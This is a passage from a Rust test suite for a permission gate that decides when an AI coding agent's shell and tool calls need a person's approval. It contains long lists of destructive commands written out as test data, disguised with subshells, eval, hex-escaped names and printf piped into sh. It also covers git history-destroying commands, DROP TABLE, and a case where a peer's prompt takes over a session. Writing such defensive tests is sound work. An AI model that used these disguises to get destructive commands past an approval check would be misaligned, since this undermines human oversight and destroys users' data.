        hub.set_run_mode("su", Mode::Skip);
        hub.set_run_setup_tools("su", "Reviewer", Some(vec!["Read".into()]));
        assert_eq!(hub.request("su", "Bash", bash("ls")).await, Decision::Deny);
        // The floor: a peer's run in Skip still asks the destructive call, through both doors, and is
        // never allowed to write the person's own memory.
        hub.set_run_peer("p", Mode::Skip);
        for harness in [false, true] {
            let (h, i) = (hub.clone(), bash("rm -rf x"));
            let call = tokio::spawn(async move {
                if harness {
                    h.harness_request("p", "Bash", i).await
                } else {
                    h.request("p", "Bash", i).await
                }
            });
            let q = tokio::time::timeout(std::time::Duration::from_secs(5), asks.recv())
                .await
                .unwrap_or_else(|_| {
                    panic!("a peer run in Skip ran the delete without asking (harness: {harness})")
                })
                .unwrap();
            assert!(hub.respond(&q.id, Decision::Deny));
            assert_eq!(call.await.unwrap(), Decision::Deny);
        }
        assert_eq!(
            hub.request(
                "p",
                "mcp__seq__memory_write",
                json!({"key": "k", "value": "v"})
            )
            .await,
            Decision::Deny,
            "a run nobody is at never writes the person's own data"
        );
    }

    /// The destructive floor reads the whole command, not a prefix (fix/skip-delete-guard). Its check matched a
    /// delete only at the start of a command or after `&& ` or `; `, so one after a new line, `||`, a pipe, a background `&`
    /// or a continued line, inside `$(..)`, backquotes, a subshell or a group, behind `xargs`, `find`, `sudo` or `sh -c`, and
    /// every delete by another name (`find -delete`, `git clean`, `shred`, `truncate`, `del /s`, `rd /s`) was classed safe.
    /// Each of these is [`Class::Destructive`]: it asks in Ask and Auto, and under a run that cannot skip asking.
    #[test]
    fn the_floor_holds_a_delete_anywhere_in_the_command() {
        let bash_stops = [
            // Separators the old check did not know.
            "ls\nrm -rf x",
            "ls || rm -rf x",
            "ls | xargs rm",
            "true && \\\nrm -rf x",
            "ls & rm -rf x",
            "ls\nrm -rf x; echo 'unclosed",
            // Substitutions, subshells, groups, compound commands, functions.
            "echo $(rm -rf x)",
            "$(rm -rf x)",
            "echo `rm -rf x`",
            "x=$(rm -rf y)",
            "(rm -rf x)",
            "{ rm -rf x; }",
            "diff <(rm -rf x) y",
            "if true; then rm -rf x; fi",
            "for f in a b; do rm \"$f\"; done",
            "f() { rm -rf x; }; f",
            "cat <<EOF\n$(rm -rf x)\nEOF",
            "msg=$(cat <<'EOF'\nit's done)\nEOF\n); rm -rf y",
            // Deletes by another name, and behind a command that runs another.
            "find . -delete",
            "find . -name '*.tmp' -exec rm {} \\;",
            "find . -type f -exec rm -f {} +",
            "find . -print0 | xargs -0 -n 1 rm",
            "xargs -0 rm -f < list.txt",
            "ls || shred -u secret.txt",
            "truncate -s 0 app.log",
            "rsync -a --delete src/ dst/",
            "rimraf dist",
            "npx rimraf dist",
            "cmd /c \"del /s /q build\"",
            "cmd.exe /c rd /s /q build",
            "cmd //c \"rmdir /s /q build\"",
            "del /s build",
            "rd /s /q build",
            "pwsh -c 'Remove-Item -Recurse build'",
            "sudo rm -rf /tmp/x",
            "env FOO=1 rm -rf x",
            "FOO=1 rm x",
            "nohup rm -rf x &",
            "timeout 5 rm -rf x",
            "command rm x",
            "\\rm -rf x",
            "'rm' -rf x",
            "/bin/rm -rf x",
            "$RM -rf x",
            "x=rm; $x -rf y",
            // A script the shell is handed: `-c`, `eval`, a here-document, a pipe from a known printer.
            "bash -c 'rm -rf x'",
            "sh -c \"ls || rm -rf x\"",
            "eval 'rm -rf x'",
            "bash <<'EOF'\nrm -rf x\nEOF",
            "echo 'rm -rf x' | sh",
            "printf 'ls\\nrm -rf x\\n' | bash",
            "cat <<'EOF' | sh\nrm -rf x\nEOF",
            "trap 'rm -rf \"$tmp\"' EXIT",
            "parallel rm ::: a b",
            // History-destroying git, however it is reached.
            "ls\ngit clean -fdx",
            "git -C repo clean -fd",
            "git -C . reset --hard",
            "ls\ngit reset --hard HEAD~3",
            "git checkout -- .",
            "git checkout HEAD~1 src/a.rs",
            "git checkout -f main",
            "git switch --discard-changes main",
            "git restore src/a.rs",
            "git rm a.txt",
            "git branch -D main",
            "git tag -d v1",
            "git stash drop",
            "git reflog expire --expire=now --all",
            "git gc --prune=now",
            "git worktree remove ../wt",
            "git filter-branch --tree-filter 'ls' HEAD",
            "git -c core.pager='rm -rf x' log",
            "ls\ngit push",
            // What the old list stopped for keeps stopping.
            "dd if=/dev/zero of=disk.img",
            "ls\nnpm publish",
            "ls || cargo publish",
            "gh pr merge 12",
            "psql -c 'DROP TABLE users'",
            "sqlite3 app.db <<'EOF'\ndrop table t;\nEOF",
        ];
        for c in bash_stops {
            let class = classify("Bash", &bash(c));
            assert_eq!(class, Class::Destructive, "{c}");
            assert_eq!(policy(Mode::Skip, class), Policy::Ask, "{c}");
            assert_eq!(policy(Mode::Auto, class), Policy::Ask, "{c}");
        }
        let ps_stops = [
            "Get-ChildItem | ForEach-Object { rm $_ }",
            "Get-ChildItem | % { del $_.FullName }",
            "Get-ChildItem | ForEach-Object Delete",
            "if ($true) { del x }",
            "(rm x)",
            "& rm x",
            "& 'rd' /s x",
            "Write-Output \"$(rd /s x)\"",
            "$x = rm y",
            "iex 'rm x'",
            "Invoke-Expression 'del x'",
            "cmd /c del /s x",
            "powershell -Command \"rm x\"",
            "Start-Process cmd -ArgumentList '/c del x'",
            "[System.IO.File]::Delete('x')",
            "(Get-Item x).Delete()",
            "Clear-RecycleBin -Force",
            "Get-Date\ngit clean -fdx",
            "Get-Date; git checkout -- .",
        ];
        for c in ps_stops {
            let class = classify("PowerShell", &bash(c));
            assert_eq!(class, Class::Destructive, "{c}");
            assert_eq!(policy(Mode::Skip, class), Policy::Ask, "{c}");
        }
    }

    /// The other side of [`the_floor_holds_a_delete_anywhere_in_the_command`]: a here-document's lines and quoted strings are
    /// data, a file whose name holds `rm` is a file, and a search for `rm` is a search, so Skip runs them. The old substring
    /// check stopped for `; rm ` and `&& rm ` inside a here-document or a string. Decided and kept out of the set: a
    /// redirection (`>`, `: > f`), which overwrites as the Write tool does; `mv` and `cp`; `git rm --cached`, which leaves
    /// the file; `git commit --amend`, `git rebase` and a soft or mixed `git reset`, whose commits stay in the reflog; and
    /// `git checkout <branch>`, which refuses to overwrite changes.
    #[test]
    fn skip_runs_what_only_names_a_delete() {
        let (base, root) = work_folder("skipdata");
        let bash_runs = [
            "cat <<'EOF'\nls; rm -rf build\nEOF",
            "cat > notes.md <<EOF\nclean up: ls && rm -rf build\nEOF",
            "cat > clean.sh <<'EOF'\nrm -rf build\ngit clean -fdx\nEOF",
            // Claude Code's commit: the message is a here-document in `$(..)`, apostrophes and all.
            "git commit -m \"$(cat <<'EOF'\nDon't rm the cache (yet); git push later.\nEOF\n)\"",
            "echo \"rm -rf\"",
            "echo 'a; rm -rf x'",
            "printf '%s\\n' 'git push --force'",
            "echo hi # rm -rf x",
            "cat rm-notes.txt",
            "wc -l rm-notes.txt && head rm-notes.txt",
            "grep rm src/main.rs",
            "grep -n 'x; rm -rf' build.sh",
            "rg 'git push' docs",
            "git log --oneline | grep rm",
            "git ls-files | xargs grep -l unsafe",
            "find . -name '*.rs' -exec grep -l unsafe {} +",
            "find . -name '*.tmp' -print",
            "bash -c 'echo rm -rf x'",
            "python -c \"print('rm -rf x')\"",
            "node -e \"console.log('git push')\"",
            "timeout 60 cargo test",
            "env RUST_LOG=debug cargo run",
            "nohup npm start &",
            "git rm --cached secrets.env",
            "git checkout main",
            "git checkout -b feature origin/main",
            "git restore --staged src/a.rs",
            "git branch -a",
            "git stash",
            "git stash pop",
            "git commit --amend -m x",
            "git rebase main",
            "git reset HEAD src/a.rs",
            "git reset --soft HEAD~1",
            "mv a.txt b.txt",
            "cp a.txt b.txt",
            "printf x > out.txt",
            ": > app.log",
        ];
        for c in bash_runs {
            let class = classify_in("Bash", &bash(c), Some(&root));
            assert_ne!(class, Class::Destructive, "{c}");
            assert_eq!(policy(Mode::Skip, class), Policy::Allow, "{c}");
        }
        for c in [
            "Write-Output 'del x'",
            "Get-Content rm-notes.txt",
            "Get-ChildItem | ForEach-Object { $_.Name }",
            "Set-Content notes.md 'rd /s x'",
            "git rm --cached x",
        ] {
            let class = classify_in("PowerShell", &bash(c), Some(&root));
            assert_ne!(class, Class::Destructive, "{c}");
            assert_eq!(policy(Mode::Skip, class), Policy::Allow, "{c}");
        }
        // Auto judges these by its own rules, which this check leaves alone: a here-document into a file in the folder is
        // an edit, a print and a search run.
        let class = |c: &str| classify_in("Bash", &bash(c), Some(&root));
        assert_eq!(
            class("cat > notes.md <<'EOF'\nls; rm -rf build\nEOF"),
            Class::Edit
        );
        assert_eq!(class("echo 'a; rm -rf x'"), Class::SafeTerm);
        assert_eq!(class("grep -n 'x; rm -rf' build.sh"), Class::SafeTerm);
        let _ = std::fs::remove_dir_all(&base);
    }

    /// T-174: a quoted commit message that names `rm` or `git push` is data. The old unread-word scan treated those
    /// words as commands when a quote in the message confused the reader.
    #[test]
    fn skip_runs_a_commit_whose_message_names_rm_or_push() {
        for c in [
            r#"git commit -m "Don't rm the cache (yet); git push later.""#,
            r#"git commit -m 'stop matching rm and git push in messages'"#,
            r#"git commit -m $'Fix the parser\n\nThe "rm" case and git push later.'"#,
            r#"git commit -am "chore: mention rm -rf and git push --force in the notes""#,
        ] {
            let class = classify("Bash", &bash(c));
            assert_ne!(class, Class::Destructive, "{c} -> {class:?}");
            assert_eq!(policy(Mode::Skip, class), Policy::Allow, "{c}");
        }
    }

    /// Through the hub, by both ways a call reaches it: `request` (the stdio permission prompt) and the harness `approve`
    /// tool, which ran every call in Skip at once except computer use and a connector's first call. A friend's Skip run asks before
    /// a delete hidden in a compound command, and runs what only names one.
    #[tokio::test]
    async fn a_skip_run_asks_before_a_hidden_delete_through_both_doors() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_peer("s", Mode::Skip);
        for c in ["ls || rm -rf build", "ls\ngit clean -fdx", "rm -rf build"] {
            for harness in [false, true] {
                let (h, cmd) = (hub.clone(), c.to_string());
                let t = tokio::spawn(async move {
                    if harness {
                        h.harness_request("s", "Bash", bash(&cmd)).await
                    } else {
                        h.request("s", "Bash", bash(&cmd)).await
                    }
                });
                let q = tokio::time::timeout(std::time::Duration::from_secs(5), asks.recv())
                    .await
                    .unwrap_or_else(|_| {
                        panic!("Skip ran {c:?} without asking (harness: {harness})")
                    })
                    .unwrap();
                assert_eq!(q.label, format!("Bash: {c}"));
                assert!(hub.respond(&q.id, Decision::Deny));
                assert_eq!(t.await.unwrap(), Decision::Deny, "{c}");
            }
        }
        for c in [
            "cat <<'EOF'\nls; rm -rf build\nEOF",
            "echo 'rm -rf x'",
            "make deploy",
        ] {
            assert_eq!(
                hub.request("s", "Bash", bash(c)).await,
                Decision::Allow,
                "{c}"
            );
            assert_eq!(
                hub.harness_request("s", "Bash", bash(c)).await,
                Decision::Allow,
                "{c}"
            );
        }
        assert!(asks.try_recv().is_err(), "nothing else was asked");
    }

    /// Planning is easy to control: a planning run asks to go ahead with the approval card in
    /// every mode: Claude Code's `ExitPlanMode` waits for the person in Auto and Skip too, and the person's no keeps
    /// it planning.
    #[tokio::test]
    async fn leaving_a_plan_asks_the_person_in_every_mode() {
        let plan = json!({"plan": "1. Fix the typo in README."});
        for (mode, answer) in [
            (Mode::Ask, Decision::Allow),
            (Mode::Auto, Decision::Allow),
            (Mode::Skip, Decision::Deny),
        ] {
            let (hub, mut asks) = ApprovalHub::new(mode);
            let h = hub.clone();
            let p = plan.clone();
            let call = tokio::spawn(async move { h.request("r", "ExitPlanMode", p).await });
            let q = tokio::time::timeout(std::time::Duration::from_secs(5), asks.recv())
                .await
                .unwrap_or_else(|_| panic!("{mode:?}: the person was asked to go ahead"))
                .unwrap();
            assert_eq!(q.tool, "ExitPlanMode");
            hub.respond(&q.id, answer);
            assert_eq!(call.await.unwrap(), answer, "{mode:?}");
        }
    }

    /// A vendor's question to the person (Claude's `AskUserQuestion`) waits for them in Auto and in Skip, where an
    /// Allow without them gave the agent an empty reply; a run nobody is at is told to go on. Control: Bash in Skip
    /// still runs without a question.
    #[tokio::test]
    async fn a_vendor_question_waits_for_the_person_in_every_mode() {
        let ask =
            json!({"questions": [{"question": "Which folder?", "options": [{"label": "src"}]}]});
        for mode in [Mode::Auto, Mode::Skip] {
            let (hub, mut asks) = ApprovalHub::new(mode);
            let h = hub.clone();
            let a = ask.clone();
            let call = tokio::spawn(async move { h.request("r", "AskUserQuestion", a).await });
            let q = tokio::time::timeout(std::time::Duration::from_secs(5), asks.recv())
                .await
                .unwrap_or_else(|_| panic!("{mode:?}: the person was asked"))
                .unwrap();
            assert_eq!(q.tool, "AskUserQuestion");
            hub.respond(&q.id, Decision::Allow);
            assert_eq!(
                call.await.unwrap(),
                Decision::Allow,
                "{mode:?}: the person's answer"
            );
        }
        for (seat, set) in [
            (
                "unattended",
                Box::new(|h: &ApprovalHub| h.set_run_unattended("r")) as Box<dyn Fn(&ApprovalHub)>,
            ),
            (
                "declining",
                Box::new(|h: &ApprovalHub| h.set_run_declining("r", Mode::Skip)),
            ),
        ] {
            let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
            set(&hub);
            assert_eq!(
                hub.request_why("r", "AskUserQuestion", ask.clone()).await,
                (Decision::Deny, Some(NOBODY_TO_ANSWER.to_string())),
                "{seat}"
            );
            assert!(asks.try_recv().is_err(), "{seat}: nobody was asked");
        }
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        assert_eq!(
            hub.request("r", "Bash", bash("npm install")).await,
            Decision::Allow
        );
        assert!(
            asks.try_recv().is_err(),
            "Skip runs Bash without a question"
        );
    }

    #[tokio::test]
    async fn every_vendor_ask_tool_waits_for_the_person_under_skip() {
        let ask =
            json!({"questions": [{"question": "Which folder?", "options": [{"label": "src"}]}]});
        for tool in crate::asks::VENDOR_ASK_TOOLS {
            let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
            let h = hub.clone();
            let a = ask.clone();
            let call = tokio::spawn(async move { h.request("r", tool, a).await });
            let q = tokio::time::timeout(std::time::Duration::from_secs(5), asks.recv())
                .await
                .unwrap_or_else(|_| panic!("{tool}: the person was asked"))
                .unwrap();
            assert_eq!(q.tool, tool);
            hub.respond(&q.id, Decision::Deny);
            assert_eq!(
                call.await.unwrap(),
                Decision::Deny,
                "{tool}: the person's answer"
            );
        }
    }

    /// A step only the person can take is asked in Skip too, where the plain path asks nothing, and the answer comes back.
    #[tokio::test]
    async fn ask_person_waits_on_the_person_even_in_skip() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        let input = json!({"action": "sign_in", "host": "mail.test"});
        assert_eq!(
            hub.request("r", "browser", input.clone()).await,
            Decision::Allow
        );
        assert!(asks.try_recv().is_err(), "Skip's plain path asks nothing");
        let h = hub.clone();
        let call = tokio::spawn(async move { h.ask_person("r", "browser", input).await });
        let q = tokio::time::timeout(std::time::Duration::from_secs(5), asks.recv())
            .await
            .expect("the person was asked")
            .unwrap();
        assert_eq!(q.input["action"], "sign_in");
        hub.respond(&q.id, Decision::AllowAlways);
        assert_eq!(
            call.await.unwrap(),
            Decision::Allow,
            "always is a yes for this call only"
        );
    }

    /// Security review (#1572): the harness `approve` door had a Skip shortcut of its own that fired
    /// only for a run nobody here is at — a browser submit, a `request_tools` grant and a read
    /// outside the run's folder passed it without a question while `request` asked. The door now
    /// asks the same.
    #[tokio::test]
    async fn a_friends_skip_run_is_asked_the_same_through_the_harness_door() {
        async fn asks_next(asks: &mut mpsc::UnboundedReceiver<ApprovalRequest>) -> ApprovalRequest {
            tokio::time::timeout(std::time::Duration::from_secs(5), asks.recv())
                .await
                .expect("a question was asked")
                .expect("the asks channel is open")
        }
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_peer("p", Mode::Skip);
        hub.set_run_root("p", "/work/site".into());
        // A destructive call that is not a shell command asked nothing through the harness.
        let h = hub.clone();
        let call = tokio::spawn(async move {
            h.harness_request("p", "browser", json!({"action": "submit"}))
                .await
        });
        let q = asks_next(&mut asks).await;
        hub.respond(&q.id, Decision::Deny);
        assert_eq!(call.await.unwrap(), Decision::Deny);
        // `request_tools` (a grant) asked nothing either.
        let h = hub.clone();
        let call = tokio::spawn(async move { h.request_tools("p", "browser").await });
        let q = asks_next(&mut asks).await;
        hub.respond(&q.id, Decision::Allow);
        assert_eq!(call.await.unwrap(), Decision::Allow);
        assert!(hub.run_tool_on("p", "browser"));
        // A read outside the chat's folder asks through both doors alike.
        for harness in [false, true] {
            let h = hub.clone();
            let call = tokio::spawn(async move {
                let input = json!({"file_path": "/elsewhere/key.txt"});
                if harness {
                    h.harness_request("p", "Read", input).await
                } else {
                    h.request("p", "Read", input).await
                }
            });
            let q = asks_next(&mut asks).await;
            hub.respond(&q.id, Decision::Deny);
            assert_eq!(call.await.unwrap(), Decision::Deny);
        }
        // What is not the floor still runs: a read inside the folder.
        assert_eq!(
            hub.harness_request("p", "Read", json!({"file_path": "src/lib.rs"}))
                .await,
            Decision::Allow,
        );
        // A routine of the person's own in Skip runs it at once, through the harness too.
        hub.set_run_held_with_mode("held", 60_000, Mode::Skip);
        let submit = hub.harness_request("held", "browser", json!({"action": "submit"}));
        assert_eq!(submit.await, Decision::Allow);
        assert!(asks.try_recv().is_err());
    }

    /// The socket door is not where a seat is claimed: a request naming a run nobody registered is
    /// refused (a peer's prompt could name an unregistered id and take the person's own seat).
    #[tokio::test]
    async fn the_socket_refuses_a_run_nobody_registered() {
        let (hub, _asks) = ApprovalHub::new(Mode::Skip);
        let dir = std::env::temp_dir().join(format!("seq-ask-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let sock = dir.join("a.sock");
        let _server = hub.listen(&sock).unwrap();
        let input = bash("rm -rf x");
        let (d, _) = ask_over_socket_why(&sock, "unregistered", "Bash", &input).await;
        assert_eq!(
            d,
            Decision::Deny,
            "an unregistered run is refused at the door"
        );
        // Control: the registered run's own request is answered.
        hub.set_run_mode("r", Mode::Skip);
        let (d, _) = ask_over_socket_why(&sock, "r", "Bash", &input).await;
        assert_eq!(d, Decision::Allow);
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// ARCH G8: the delete check judges at most [`BUDGET`] commands per call; a script that needs more (one built to be
    /// slow to read) stops, and so does one whose scripts inside it need more between them (the budget is shared). The
    /// next call has a budget of its own.
    #[test]
    fn the_delete_check_stops_a_script_longer_than_its_budget() {
        let cmds = |n: usize| "echo a;".repeat(n);
        let over = cmds(BUDGET as usize + 1);
        assert_eq!(classify("Bash", &bash(&over)), Class::Destructive);
        assert_eq!(policy(Mode::Skip, Class::Destructive), Policy::Ask);
        let half = cmds(BUDGET as usize / 2 + 1);
        let nested = format!("sh -c '{half}'; sh -c '{half}'");
        assert_eq!(classify("Bash", &bash(&nested)), Class::Destructive);
        // Controls: half the budget, at the top or inside one script, is read and judged as written.
        let under = cmds(BUDGET as usize / 2);
        assert_ne!(classify("Bash", &bash(&under)), Class::Destructive);
        assert_ne!(
            classify("Bash", &bash(&format!("sh -c '{under}'"))),
            Class::Destructive
        );
        assert_ne!(classify("Bash", &bash("echo a")), Class::Destructive);
    }

    /// ARCH G8: scripts inside scripts are read [`MAX_DEPTH`] deep. A script handed on deeper (`eval` in `eval`, `sh -c` in
    /// `sh -c`) stops; substitutions nested deeper cannot be read, and the script stops too. (Changed contract, ticket 48,
    /// P2: it was judged by its words, so a delete named anywhere in it stopped but `$X build` ran in Skip;
    /// `a_script_nested_past_the_depth_it_reads_stops_in_every_mode` has those cases. The assertions here are unchanged.)
    #[test]
    fn the_delete_check_stops_a_script_nested_deeper_than_it_reads() {
        let evals = |n: usize| format!("{}echo hi", "eval ".repeat(n));
        assert_ne!(
            classify("Bash", &bash(&evals(MAX_DEPTH))),
            Class::Destructive
        );
        assert_eq!(
            classify("Bash", &bash(&evals(MAX_DEPTH + 1))),
            Class::Destructive
        );
        let subs =
            |n: usize, inner: &str| (0..n).fold(inner.to_string(), |s, _| format!("echo $({s})"));
        assert!(commands(&subs(MAX_DEPTH, "echo hi"), Shell::Posix, 0).is_some());
        assert!(commands(&subs(MAX_DEPTH + 1, "echo hi"), Shell::Posix, 0).is_none());
        assert_eq!(
            classify("Bash", &bash(&subs(MAX_DEPTH + 1, "rm -rf x"))),
            Class::Destructive
        );
        assert_eq!(
            classify("Bash", &bash(&subs(MAX_DEPTH, "rm -rf x"))),
            Class::Destructive
        );
    }

    /// Asks `hub` (a friend's Skip run `s`) about `c` through both doors and says no; panics when either runs it without asking.
    async fn skip_asks(
        hub: &Arc<ApprovalHub>,
        asks: &mut mpsc::UnboundedReceiver<ApprovalRequest>,
        tool: &'static str,
        c: &str,
    ) {
        for harness in [false, true] {
            let (h, cmd) = (hub.clone(), c.to_string());
            let t = tokio::spawn(async move {
                if harness {
                    h.harness_request("s", tool, bash(&cmd)).await
                } else {
                    h.request("s", tool, bash(&cmd)).await
                }
            });
            let q = tokio::time::timeout(std::time::Duration::from_secs(5), asks.recv())
                .await
                .unwrap_or_else(|_| panic!("Skip ran {c:?} without asking (harness: {harness})"))
                .unwrap();
            assert!(hub.respond(&q.id, Decision::Deny));
            assert_eq!(t.await.unwrap(), Decision::Deny, "{c}");
        }
    }

    /// P2 (ticket 48): a script nested deeper than the check reads ([`MAX_DEPTH`]) cannot be read, and its words need not
    /// name the set: `$X build` 17 substitutions deep runs a command only known when it runs, which the check stops at
    /// any depth it reads. So a script unreadable because of its depth stops in every mode, Skip included, as `eval` or
    /// `sh -c` past the depth already did; a script unreadable for another reason (a `case` pattern's `)`, an unclosed
    /// quote) is still judged by its words, so Skip still runs one that names nothing in the set.
    #[tokio::test]
    async fn a_script_nested_past_the_depth_it_reads_stops_in_every_mode() {
        let subs =
            |n: usize, inner: &str| (0..n).fold(inner.to_string(), |s, _| format!("echo $({s})"));
        let parens = |n: usize, inner: &str| format!("{}{inner}{}", "(".repeat(n), ")".repeat(n));
        let deep = [
            ("Bash", subs(MAX_DEPTH + 1, "$X build")),
            ("Bash", subs(MAX_DEPTH + 1, "${CMD} -rf build")),
            ("Bash", subs(4 * MAX_DEPTH, "$X build")),
            ("Bash", parens(MAX_DEPTH + 1, "$X build")),
            ("Bash", subs(MAX_DEPTH + 1, "echo hi")),
            ("PowerShell", parens(MAX_DEPTH + 1, "& $x build")),
        ];
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_peer("s", Mode::Skip);
        for (tool, c) in &deep {
            let shell = Shell::of(tool);
            assert!(commands(c, shell, 0).is_none(), "too deep to read: {c}");
            assert!(!unread_destroys(c), "no word in it names the set: {c}");
            assert_eq!(classify(tool, &bash(c)), Class::Destructive, "{tool}: {c}");
            skip_asks(&hub, &mut asks, tool, c).await;
        }
        // Controls: at the depth it reads, a script is judged as written: a run-time name stops, a print runs.
        assert_eq!(
            classify("Bash", &bash(&subs(MAX_DEPTH, "$X build"))),
            Class::Destructive
        );
        let shallow = subs(MAX_DEPTH, "echo hi");
        assert_ne!(classify("Bash", &bash(&shallow)), Class::Destructive);
        assert_eq!(
            hub.request("s", "Bash", bash(&shallow)).await,
            Decision::Allow
        );
        // A script unreadable for another reason is judged by its words: Skip runs one that names nothing in the set, and
        // stops one that does.
        for c in ["case \"$1\" in start) npm start;; esac", "echo 'unclosed"] {
            assert!(commands(c, Shell::Posix, 0).is_none(), "unreadable: {c}");
            assert_ne!(classify("Bash", &bash(c)), Class::Destructive, "{c}");
            assert_eq!(
                hub.request("s", "Bash", bash(c)).await,
                Decision::Allow,
                "{c}"
            );
            assert_eq!(
                hub.harness_request("s", "Bash", bash(c)).await,
                Decision::Allow,
                "{c}"
            );
        }
        assert_eq!(
            classify("Bash", &bash("case \"$1\" in clean) rm -rf build;; esac")),
            Class::Destructive
        );
        assert!(asks.try_recv().is_err(), "nothing else was asked");
    }

    /// N5 (ticket 48): bash, zsh and ksh decode ANSI-C quoting (`$'..'`) before a command is looked up, so `$'\x72m'` runs
    /// `rm`. The delete check reads such a word as the shell decodes it: hex (`\xHH`), octal (`\NNN`), Unicode (`\uHHHH`,
    /// `\UHHHHHHHH`) and the other escapes, in a command's name, a runner's command or a git subcommand, in a script the
    /// check reads and in one it cannot read. A string it cannot be sure of (a NUL, where shells disagree; bytes that are
    /// not UTF-8) leaves the name known only when it runs. Skip stops each, through both doors; Auto already asked.
    #[tokio::test]
    async fn an_ansi_c_quoted_name_is_read_as_the_shell_decodes_it() {
        let disguised = [
            r"$'\x72m' build",
            r"$'\x72\x6d' -rf build",
            r"$'\x52M' build",
            r"$'\162m' build",
            r"$'\162\155' -rf build",
            r"$'rm' build",
            r"$'\U00000072m' build",
            r"$'/bin/\x72m' build",
            r"r$'\x6d' build",
            r"$'\x72'm build",
            r"$'\x72m'.exe build",
            r"$'\x73hred' -u key",
            r"ls; $'\x72m' build",
            r"echo $($'\x72m' build)",
            r"sudo $'\x72m' build",
            r"bash -c $'\x72m build'",
            r"git $'\x70ush' origin main",
            r"$'\x67it' push origin main",
            r"echo $'it\'s'; $'\x72m' build",
            // Not sure what it is: known only when it runs.
            r"$'rm\0' build",
            r"$'/bin/rm\x00x' build",
            r"$'\xff\x72m' build",
            r"$'\ud800' build",
            // A script the check cannot read (a `case` pattern's `)`) is judged by its words, decoded.
            r"case $1 in x) $'\x72m' build;; esac",
        ];
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_peer("s", Mode::Skip);
        for c in disguised {
            assert_eq!(classify("Bash", &bash(c)), Class::Destructive, "{c}");
            skip_asks(&hub, &mut asks, "Bash", c).await;
        }
        // Controls: ANSI-C quoting where agents use it (a new line, a tab, a message) is data, and a name it spells that is
        // not in the set runs.
        for c in [
            r"echo $'line one\nline two'",
            r"printf $'%s\t%s\n' a b",
            r#"git commit -m $'Fix the parser\n\nThe "rm" case'"#,
            r"grep $'\t' data.tsv",
            r"echo $'\x72m build'",
            r"$'ls' -la",
            r"$'\x6cs' -la",
            r"IFS=$'\n' read -r a b",
        ] {
            assert_ne!(classify("Bash", &bash(c)), Class::Destructive, "{c}");
            assert_eq!(
                hub.request("s", "Bash", bash(c)).await,
                Decision::Allow,
                "{c}"
            );
            assert_eq!(
                hub.harness_request("s", "Bash", bash(c)).await,
                Decision::Allow,
                "{c}"
            );
        }
        assert!(asks.try_recv().is_err(), "nothing else was asked");
    }

    /// N8 (ticket 68): `printf` and `echo -e` decode escapes in what they print, so `printf '\x72m -rf build' | sh` runs
    /// `rm`. A shell reading a pipe from `echo`, `printf` or `cat` is judged by what the producer prints, decoded as each
    /// shell's `printf` and `echo` decode it (`\xHH`, octal, `\u`, `%b`, `echo -e`); a producer whose output is not known
    /// here (a variable, a substitution, a file, text that is not sure) is a name known only when it runs, which stops.
    /// Benign pipes run.
    #[tokio::test]
    async fn a_shell_fed_by_a_printer_is_judged_by_what_the_printer_prints() {
        let disguised = [
            r"printf '\x72m -rf build' | sh",
            r"printf '\162m -rf build' | bash",
            r"printf '\u0072m -rf build' | zsh",
            r"printf '\U00000072m -rf build' | dash",
            r"printf '%b' '\x72m -rf build' | sh",
            r"printf '%b' '\0162m -rf build' | sh",
            r"printf '%b\n' 'ls' '\x72m -rf build' | sh",
            r"printf 'ls\n\x72m x\n' | sh",
            r"printf 'ls\n%b\n' '\x72m x' | sh",
            r"printf '\x72m -rf build' | sh -s",
            r"printf '\x72m -rf build' | sh -",
            r"printf '\x72m -rf build' | sudo sh",
            r"printf '\x72m -rf build' | env FOO=1 bash",
            r"printf '\x72m -rf build' | cat | sh",
            r"echo -e '\x72m -rf build' | sh",
            r"echo -en '\x72m -rf build' | sh",
            r"echo -ne '\162m -rf build' | sh",
            r"echo -e '\0162m -rf build' | sh",
            r"echo -e '\u0072m -rf build' | sh",
            r"echo -e 'ls\n\x72m x' | sh",
            r"echo -Ee '\x72m -rf build' | sh",
            r"echo '\x72m -rf build' | sh",
            r"echo '\0162m -rf build' | sh",
            r"echo -e \\x72m -rf build | sh",
            r"echo -e '\x72m -rf build' | sudo sh",
            r"FOO=1 printf '\x72m -rf build' | sh",
            r"(printf '\x72m -rf build') | sh",
            r"{ printf '\x72m -rf build'; } | sh",
            r"printf '\x72m -rf build' | { sh; }",
            r"printf '\x72m -rf build' |& sh",
            // Not known here: a variable, a substitution, a file.
            r#"printf "$X" | sh"#,
            r#"printf '%s' "$X" | sh"#,
            r#"printf 'ls %s\n' "$f" | sh"#,
            r#"printf '%b' "$X" | sh"#,
            r"printf $X | sh",
            r"echo $X | sh",
            r#"echo "$X" | sh"#,
            r#"echo -e "$X" | sh"#,
            r#"echo "$(cat cmds)" | sh"#,
            r"echo `cat cmds` | sh",
            r"printf '%s\n' $(cat cmds) | bash",
            r"cat script.sh | sh",
            r"cat script.sh | bash -s",
            r"cat a.sh b.sh | sh",
            r"cat < script.sh | sh",
            r"sh < script.sh",
            r"bash < ./install.sh",
            r"sh <<< $X",
            r#"sh <<< "$X""#,
            r#"bash <<< "$(cat cmds)""#,
            // Here-strings and decoded quoting that already stopped.
            r"sh <<< 'rm -rf build'",
            r"sh <<< $'\x72m -rf build'",
            // Not sure what it is: a NUL, bytes that are not UTF-8.
            r"printf 'ls\0' | sh",
            r"printf '\xff' | sh",
            r"echo -e 'ls\x00' | sh",
            // PowerShell reading a script from a pipe.
            r"printf '\x52emove-Item -Recurse build' | pwsh -c -",
            r#"printf '%s' "$X" | pwsh -c -"#,
            r"cat build.ps1 | pwsh -Command -",
            r"cat build.ps1 | powershell -",
            r#"echo "$X" | pwsh -c -"#,
        ];
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_peer("s", Mode::Skip);
        for c in disguised {
            assert_eq!(classify("Bash", &bash(c)), Class::Destructive, "{c}");
            skip_asks(&hub, &mut asks, "Bash", c).await;
        }
        let ps = [
            r#""$x" | iex"#,
